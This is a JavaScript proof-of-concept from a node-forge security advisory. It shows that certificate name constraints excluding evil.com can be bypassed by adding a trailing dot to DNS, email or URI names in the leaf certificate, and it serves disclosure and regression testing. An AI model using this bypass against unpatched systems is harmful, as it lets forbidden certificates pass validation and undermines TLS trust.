// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-g43v-85q5-vxpx
//
// Aditay Kumar (Aditya Sunny; @adityasunny06help-coder)
//
// Regression tests: tests/unit/x509.js ("should compare host names without
// a trailing dot", "should fail closed on host names with extra dots").
//
// Run: node tests/pocs/ghsa-g43v-85q5-vxpx.js

// PoC: node-forge 1.4.4 nameConstraints excluded-subtree bypass via a
// trailing dot in the leaf name (dNSName / rfc822Name / URI host).
// "evil.com." is the same DNS name as "evil.com" (root label); hostname
// verification (e.g. OpenSSL X509_check_host) matches a SAN of "evil.com."
// for host "evil.com", but the name-constraint check does not exclude it.
// Run: npm install node-forge@1.4.4 && node poc-nc-trailing-dot.js
const forge = require('../..');
const pki = forge.pki, asn1 = forge.asn1;
const keys = pki.rsa.generateKeyPair(1024);
function mk(subject, issuer, exts) {
  const c = pki.createCertificate();
  c.publicKey = keys.publicKey; c.serialNumber = '01';
  c.validity.notBefore = new Date(Date.now() - 864e5);
  c.validity.notAfter = new Date(Date.now() + 864e5 * 365);
  c.setSubject([{name: 'commonName', value: subject}]);
  c.setIssuer([{name: 'commonName', value: issuer}]);
  c.setExtensions(exts);
  c.sign(keys.privateKey, forge.md.sha256.create());
  const der = asn1.toDer(pki.certificateToAsn1(c)).getBytes();
  return pki.certificateFromAsn1(asn1.fromDer(der));
}
const bcCA = {name: 'basicConstraints', cA: true, critical: true};
const bcLeaf = {name: 'basicConstraints', cA: false, critical: true};
const kuCA = {name: 'keyUsage', keyCertSign: true, cRLSign: true, critical: true};
function ncExcluded(type, value) {
  const gn = asn1.create(asn1.Class.CONTEXT_SPECIFIC, type, false, value);
  const subtree = asn1.create(asn1.Class.UNIVERSAL, asn1.Type.SEQUENCE, true, [gn]);
  const excl = asn1.create(asn1.Class.CONTEXT_SPECIFIC, 1, true, [subtree]);
  const nc = asn1.create(asn1.Class.UNIVERSAL, asn1.Type.SEQUENCE, true, [excl]);
  return {id: '2.5.29.30', critical: true, value: asn1.toDer(nc).getBytes()};
}
const san = (type, value) => ({name: 'subjectAltName', altNames: [{type, value}]});
const root = mk('root', 'root', [bcCA, kuCA]);
function verify(label, inter, leaf) {
  const store = pki.createCaStore(); store.addCertificate(root);
  try {
    pki.verifyCertificateChain(store, [leaf, inter]);
    console.log(label, '=> VERIFY OK');
  } catch (e) { console.log(label, '=> REJECT:', e.message, e.nameValue || ''); }
}
// excluded dNSName evil.com
const interDns = mk('inter', 'root', [bcCA, kuCA, ncExcluded(2, 'evil.com')]);
verify('excl dNS evil.com  / SAN evil.com       ', interDns, mk('leaf', 'inter', [bcLeaf, san(2, 'evil.com')]));
verify('excl dNS evil.com  / SAN www.evil.com   ', interDns, mk('leaf', 'inter', [bcLeaf, san(2, 'www.evil.com')]));
verify('excl dNS evil.com  / SAN evil.com.      ', interDns, mk('leaf', 'inter', [bcLeaf, san(2, 'evil.com.')]));
verify('excl dNS evil.com  / SAN www.evil.com.  ', interDns, mk('leaf', 'inter', [bcLeaf, san(2, 'www.evil.com.')]));
verify('excl dNS evil.com  / SAN good.com       ', interDns, mk('leaf', 'inter', [bcLeaf, san(2, 'good.com')]));
// excluded rfc822Name host evil.com
const interMail = mk('inter', 'root', [bcCA, kuCA, ncExcluded(1, 'evil.com')]);
verify('excl mail evil.com / SAN a@evil.com     ', interMail, mk('leaf', 'inter', [bcLeaf, san(1, 'a@evil.com')]));
verify('excl mail evil.com / SAN a@evil.com.    ', interMail, mk('leaf', 'inter', [bcLeaf, san(1, 'a@evil.com.')]));
// excluded URI host .evil.com
const interUri = mk('inter', 'root', [bcCA, kuCA, ncExcluded(6, '.evil.com')]);
verify('excl URI .evil.com / https://www.evil.com/  ', interUri, mk('leaf', 'inter', [bcLeaf, san(6, 'https://www.evil.com/')]));
verify('excl URI .evil.com / https://www.evil.com./ ', interUri, mk('leaf', 'inter', [bcLeaf, san(6, 'https://www.evil.com./')]));
